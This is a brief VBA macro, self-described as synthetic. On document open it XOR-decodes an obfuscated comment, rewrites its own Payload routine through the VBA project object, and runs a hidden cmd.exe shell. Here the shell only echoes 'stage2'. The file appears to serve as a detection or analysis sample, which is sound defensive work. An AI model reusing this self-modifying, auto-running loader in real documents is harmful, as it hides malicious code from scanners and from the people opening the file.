Attribute VB_Name = "ThisDocument"
' Synthetic self-modifying macro: Document_Open decrypts the comment on
' line 16 into Payload (line 18) through the VBE, then calls it.
Private Function X(s, k)
    Dim r, i
    For i = 1 To Len(s)
        r = r & Chr(Asc(Mid$(s, i, 1)) Xor k)
    Next
    X = r
End Function
Private Sub Document_Open()
    With ActiveDocument.VBProject.VBComponents(1).CodeModule
        .ReplaceLine 18, X(Mid$(.Lines(16, 1), 2), 1)
    End With
    Payload
End Sub
'Bsd`udNckdbu)#VRbshqu/Ridmm#(/Sto!#ble/dyd!.b!dbin!ru`fd3#-!1
Private Sub Payload()
    '
End Sub
